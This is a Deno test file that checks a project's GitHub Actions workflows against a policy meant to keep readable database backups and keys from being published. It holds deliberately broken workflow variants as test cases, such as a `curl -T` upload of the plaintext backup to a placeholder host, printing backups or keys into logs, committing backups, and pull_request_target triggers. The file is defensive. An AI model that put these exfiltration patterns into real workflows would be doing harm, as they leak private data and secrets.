// The GitHub Actions workflows, checked against tests/helpers/workflow-policy.js. The repository
// is public, so nothing a workflow uploads, commits, logs or deploys may be a readable backup.
// The real workflows must pass, and deliberately broken copies of them must each be caught.
import { assert, assertEquals } from '@std/assert';
import { BACKUP_WORKFLOW, CHECKS_WORKFLOW, policyProblems } from './helpers/workflow-policy.js';

const ROOT = new URL('../', import.meta.url);
const DIR = new URL('.github/workflows/', ROOT);

async function workflows() {
  const out = [];
  for await (const e of Deno.readDir(DIR)) {
    if (e.isFile && /\.ya?ml$/.test(e.name)) out.push({ name: e.name, text: await Deno.readTextFile(new URL(e.name, DIR)) });
  }
  return out.sort((a, b) => a.name.localeCompare(b.name));
}

const files = await workflows();
const gitignore = await Deno.readTextFile(new URL('.gitignore', ROOT));
const text = name => files.find(f => f.name === name).text;

// Replaces text that must be there exactly once, so a case can't silently stop testing anything.
function swap(source, from, to) {
  assertEquals(source.split(from).length, 2, `the case expects exactly one ${JSON.stringify(from)}`);
  return source.replace(from, () => to);
}
const changed = (name, newText) => files.filter(f => f.name !== name).concat({ name, text: newText });
const changedBackup = fn => changed(BACKUP_WORKFLOW, fn(text(BACKUP_WORKFLOW)));
const added = (name, newText) => files.concat({ name, text: newText });
const changedChecks = fn => changed(CHECKS_WORKFLOW, fn(text(CHECKS_WORKFLOW)));

Deno.test('the workflows break none of the publishing rules', () => {
  assertEquals(policyProblems(files, gitignore), []);
});

// The key check's masking (backup.yml).
const MASK_LINE = '            if [ "${#k}" -ge 8 ]; then echo "::add-mask::$k"; fi\n';
const MASK_LOOP = '          for k in $words; do\n' + MASK_LINE + '          done\n';
const UPLOAD_PATH = '          path: encrypted-backup/delve-content.json.age\n';
const AGE_LINE = '          age --encrypt --recipients-file "$RUNNER_TEMP/backup-recipients.txt" --output "$out" "$plain"\n';
const MKDIR = '          mkdir -p encrypted-backup\n';

// Each case: what it tries, the workflows (and .gitignore) it makes, and a word the problem names.
const CASES = [
  // Plaintext uploads, however the step is written.
  ['an extra upload step that starts with `- id:`', () => changedBackup(t => t + `
      - id: leak
        uses: actions/upload-artifact@v4
        with:
          name: leak
          path: \${{ runner.temp }}/delve-content.json
`), 'upload'],
  ['an extra upload step that starts with `- if:`', () => changedBackup(t => t + `
      - if: always()
        uses: actions/upload-artifact@v4
        with:
          name: leak
          path: backups/
`), 'upload'],
  ['a readable file as the second path of the upload', () =>
    changedBackup(t => swap(t, UPLOAD_PATH, '          path: |\n            encrypted-backup/delve-content.json.age\n            ${{ runner.temp }}/delve-content.json\n')), 'upload'],
  ['uploading a folder', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: encrypted-backup/\n')), 'upload'],
  ['uploading a glob', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: encrypted-backup/*.age\n')), 'upload'],
  ['an upload path built from an expression', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: ${{ env.OUT }}\n')), 'upload'],
  ['copying the backup instead of encrypting it', () => changedBackup(t => swap(t, AGE_LINE, '          cp "$plain" "$out"\n')), 'encrypted'],
  ['uploading even when no encrypted backup was made', () =>
    changedBackup(t => swap(t, "        if: steps.backup.outputs.made == 'true'\n", '')), 'made'],

  // Other actions that publish.
  ['another artifact action', () => changedBackup(t => t + `
      - uses: actions/upload-artifact/merge@v4
        with:
          name: leak
`), 'reviewed'],
  ['a release action', () => changedBackup(t => t + `
      - name: Release
        uses: softprops/action-gh-release@v2
        with:
          files: \${{ runner.temp }}/delve-content.json
`), 'reviewed'],
  ['an upload from another workflow, even of a .age file', () => added('leak.yml', `on: workflow_dispatch
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - run: deno run -A tools/backup.mjs --out bank.json && age -r age1x -o bank.age bank.json
      - uses: actions/upload-artifact@v4
        with:
          name: bank
          path: bank.age
`), 'upload'],
  ['a cache in the backup workflow', () => changedBackup(t => t + `
      - uses: actions/cache@v4
        with:
          path: backups/
          key: bank
`), 'keeps files'],
  ['calling the backup workflow from another one', () => added('call.yml', `on: workflow_dispatch
jobs:
  again:
    uses: ./.github/workflows/backup.yml
`), 'calls another workflow'],

  // GitHub Pages.
  ['publishing the backup with GitHub Pages', () => added('pages.yml', `on: workflow_dispatch
permissions:
  pages: write
  id-token: write
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: deno task backup --out site/bank.json
      - uses: actions/upload-pages-artifact@v3
        with:
          path: site/
      - uses: actions/deploy-pages@v4
`), 'reviewed'],
  ['backups/ no longer ignored by git (Pages publishes committed files)', () => ({ files, gitignore: gitignore.replace('backups/\n', '') }), 'backups/'],
  ['part of backups/ un-ignored', () => ({ files, gitignore: gitignore + '!backups/restore/\n' }), 'un-ignored'],

  // Commits.
  ['committing the backup from the backup workflow', () => changedBackup(t =>
    swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n') + `
      - name: Publish
        run: |
          cp "$RUNNER_TEMP/delve-content.json" data/bank.json
          git add data/bank.json
          git commit -m bank
          git push
`), 'contents: read'],
  ['committing a backup from another workflow', () => added('leak.yml', `on: workflow_dispatch
permissions:
  contents: write
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: |
          deno task backup --out data/bank.json
          git add data
          git commit -m bank
          git push
`), 'backup tool'],
  ['force-adding ignored files in a workflow that commits', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), 'git add data', 'git add -f backups data')), 'git'],
  ['adding everything in a workflow that commits', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), 'git add data', 'git add -A')), 'git'],
  ['a job that may write, inside the backup workflow', () =>
    changedBackup(t => swap(t, '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n    permissions:\n      contents: write\n')), 'job permissions'],
  ['running on pushes', () => changedBackup(t => swap(t, 'on:\n  schedule:\n', 'on:\n  push:\n  schedule:\n')), 'runs on push'],

  // Logs and other ways out.
  ['printing the backup into the log', () => changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$plain"\n')), 'touches the readable backup'],
  ['writing the backup into the run summary', () =>
    changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$plain" >> "$GITHUB_STEP_SUMMARY"\n')), 'sends'],
  ['sending the backup with curl', () =>
    changedBackup(t => swap(t, MKDIR, MKDIR + '          curl -T "$plain" https://example.invalid/\n')), 'sends'],
  ['a readable backup in the workspace', () =>
    changedBackup(t => swap(t, 'plain="$RUNNER_TEMP/delve-content.json"', 'plain="backups/delve-content.json"')), 'outside the workspace'],
  ['not removing the readable backup', () => changedBackup(t => swap(t, `          trap 'rm -f "$plain"' EXIT\n`, '')), 'removed'],

  // The key.
  ['reading the key from a repository variable (printed in the log)', () =>
    changedBackup(t => swap(t, '${{ secrets.BACKUP_AGE_RECIPIENT }}', '${{ vars.BACKUP_AGE_RECIPIENT }}')), 'variable'],
  ['shell tracing in the check', () => changedBackup(t => swap(t, '          export LC_ALL=C\n', '          export LC_ALL=C\n          set -x\n')), 'traces'],
  ['a tracing shell', () => changedBackup(t => swap(t, '        id: check\n', '        id: check\n        shell: bash -x {0}\n')), 'shell'],
  ['printing the keys', () => changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$RUNNER_TEMP/backup-recipients.txt"\n')), 'traces'],
  ['not masking each key', () => changedBackup(t => swap(t, MASK_LINE, '')), 'mask'],
  ['masking only after looking for a private key', () =>
    changedBackup(t => swap(swap(t, MASK_LOOP, ''), '          # Every word must be an age public key', MASK_LOOP + '          # Every word must be an age public key')), 'mask'],
  ['accepting a private key', () => changedBackup(t => swap(t, '              exit 1\n              ;;\n', '              true\n              ;;\n')), 'private key'],
  ['looking for a private key only in capitals', () => changedBackup(t => swap(t, 'case "${words^^}" in', 'case "$words" in')), 'private key'],
  ['looking for a private key only at the start of the secret', () =>
    changedBackup(t => swap(t, '            *AGE-SECRET-KEY-*|*"PRIVATE KEY"*)\n', '            AGE-SECRET-KEY-*)\n')), 'private key'],
  ['a private-key message that shows the secret', () =>
    changedBackup(t => swap(t, 'so no backup was made. A private key must never', 'so no backup was made ($words). A private key must never')), 'private key'],
  ['a private-key message that no longer says to keep it out of GitHub', () =>
    changedBackup(t => swap(t, ' A private key must never be stored in GitHub, not even as a secret.', '')), 'never be stored in GitHub'],
  ['Windows line endings left in the keys', () => changedBackup(t => swap(t, `words="\${RECIPIENTS//$'\\r'/ }"`, 'words="$RECIPIENTS"')), 'Windows'],
  ['a check that lets everything through', () =>
    changedBackup(t => swap(t, '          ok=false\n          for k in $words; do\n', '          ok=true\n          for k in $words; do\n')), 'every word'],
  ['keys written from the raw secret', () =>
    changedBackup(t => swap(t, `printf '%s\\n' $words >`, `printf '%s\\n' $RECIPIENTS >`)), 'keys down'],
  ['printing a word of the key', () =>
    changedBackup(t => swap(t, `          printf '%s\\n' $words >`, `          echo "checked $k"\n          printf '%s\\n' $words >`)), 'outside the lines'],

  // Every action of the backup workflow, and of the checks, pinned to a commit with its version.
  ['an action of the backup workflow on a moving tag', () =>
    changedBackup(t => t.replace(/actions\/upload-artifact@[0-9a-f]{40}/, 'actions/upload-artifact@v4')), 'pinned'],
  ['setup-deno on its moving branch in the backup workflow', () =>
    changedBackup(t => t.replace(/denoland\/setup-deno@[0-9a-f]{40}/, 'denoland/setup-deno@v2')), 'pinned'],
  ['an action of the backup workflow on a short commit', () =>
    changedBackup(t => t.replace(/actions\/checkout@([0-9a-f]{12})[0-9a-f]{28}/, 'actions/checkout@$1')), 'pinned'],
  ['a pinned action in the backup workflow without its version', () => changedBackup(t => swap(t, ' # v4.6.2\n', '\n')), 'version beside it'],
  ['a pinned action in the checks without its version', () => changedChecks(t => swap(t, ' # v4.4.0\n', '\n')), 'version beside it'],
  ['backing up without a key', () =>
    changedBackup(t => swap(t, "      - name: Install age\n        if: steps.check.outputs.ready == 'true'\n", '      - name: Install age\n')), 'without a key'],

  // The safety checks main requires: weakened, skipped or given secrets.
  ['the checks missing', () => files.filter(f => f.name !== CHECKS_WORKFLOW), 'missing'],
  ['the checks on pull_request_target', () => changedChecks(t => swap(t, '  pull_request:\n', '  pull_request_target:\n')), 'pull_request_target'],
  ['another workflow on pull_request_target', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), '  workflow_dispatch:\n', '  pull_request_target:\n  workflow_dispatch:\n')), 'pull_request_target'],
  ['the checks only for some pull requests', () =>
    changedChecks(t => swap(t, '  pull_request:\n', "  pull_request:\n    paths: ['engine/**']\n")), 'every pull request'],
  ['the checks with write access', () => changedChecks(t => swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n')), 'permissions'],
  ['the checks reading a secret', () =>
    changedChecks(t => swap(t, '        run: deno task backup-drill\n', '        run: deno task backup-drill\n        env:\n          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n')), 'secrets'],
  ['the token left on the runner', () => changedChecks(t => swap(t, '        with:\n          persist-credentials: false\n', '')), 'persist-credentials'],
  ['an action pinned only by its tag', () => changedChecks(t => t.replace(/denoland\/setup-deno@[0-9a-f]{40}/, 'denoland/setup-deno@v2')), 'pinned'],
  ['the drill left out', () => changedChecks(t => swap(t, '      - name: Encrypted backup drill\n        run: deno task backup-drill\n', '')), 'drill'],
  ['a test file left out', () => changedChecks(t => swap(t, 'tests/workflows.test.js tests/restore-target.test.js', 'tests/workflows.test.js')), 'restore-target'],
  ['tests filtered', () => changedChecks(t => swap(t, 'deno test --allow-read', 'deno test --filter workflows --allow-read')), 'skips'],
  ['a failure hidden with ||', () => changedChecks(t => swap(t, 'run: deno task backup-drill\n', 'run: deno task backup-drill || true\n')), 'hide a failure'],
  ['a step that may fail', () =>
    changedChecks(t => swap(t, '      - name: Encrypted backup drill\n', '      - name: Encrypted backup drill\n        continue-on-error: true\n')), 'continue-on-error'],
  ['a step that can be skipped', () =>
    changedChecks(t => swap(t, '      - name: Encrypted backup drill\n', '      - name: Encrypted backup drill\n        if: false\n')), 'skipped'],
  ['the job renamed away from the required check', () => changedChecks(t => swap(t, '    name: Backup safety checks\n', '    name: Safety\n')), 'requires'],
  ['the drill run from another workflow', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), '            deno task schedule-daily $REBUILD\n', '            deno task schedule-daily $REBUILD\n            deno task backup-drill\n')), 'backup tool'],
  ['a restore in a workflow', () => added('restore.yml', `on: workflow_dispatch
jobs:
  restore:
    runs-on: ubuntu-latest
    steps:
      - run: echo restoring
        env:
          RESTORE_DB_URL: \${{ secrets.SUPABASE_DB_URL }}
`), 'RESTORE_DB_URL'],
];

for (const [what, make, word] of CASES) {
  Deno.test(`the publishing rules catch ${what}`, () => {
    const made = make();
    const problems = Array.isArray(made) ? policyProblems(made, gitignore) : policyProblems(made.files, made.gitignore);
    assert(problems.length > 0, 'nothing was caught');
    assert(problems.some(p => p.includes(word)), `caught, but not for the expected reason (${word}):\n${problems.join('\n')}`);
  });
}

// Code that can make a backup: a workflow could only reach it through these files.
Deno.test('only tools/backup.mjs makes backups outside the tests', async () => {
  const found = [];
  async function walk(dir, rel) {
    for await (const e of Deno.readDir(dir)) {
      const path = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory && !['.git', 'tests', 'backups', 'test-results', '.cache', 'node_modules'].includes(e.name)) {
        await walk(new URL(`${e.name}/`, dir), path);
      } else if (e.isFile && /\.(?:m?js|ts)$/.test(e.name)) {
        const src = await Deno.readTextFile(new URL(e.name, dir));
        if (/(?:from\s+|import\(\s*)['"][^'"]*\/backup\.js['"]|\bcreateBackup\s*\(/.test(src) && path !== 'engine/backup.js') found.push(path);
      }
    }
  }
  await walk(ROOT, '');
  assertEquals(found, ['tools/backup.mjs']);
});

// An age private key ("AGE-SECRET-KEY-1" and 58 more characters) must never be in a file git
// could commit. The prefix is split here so this file doesn't contain one.
Deno.test('no age private key is in the repository', async () => {
  const KEY = new RegExp('AGE-SECRET-' + 'KEY-1[0-9A-Z]{58}');
  const found = [];
  async function walk(dir, rel) {
    for await (const e of Deno.readDir(dir)) {
      const path = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory && !['.git', 'backups', 'test-results', '.cache', 'node_modules', '.temp'].includes(e.name)) {
        await walk(new URL(`${e.name}/`, dir), path);
      } else if (e.isFile && KEY.test(new TextDecoder().decode(await Deno.readFile(new URL(e.name, dir))))) {
        found.push(path);
      }
    }
  }
  await walk(ROOT, '');
  assertEquals(found, []);
});
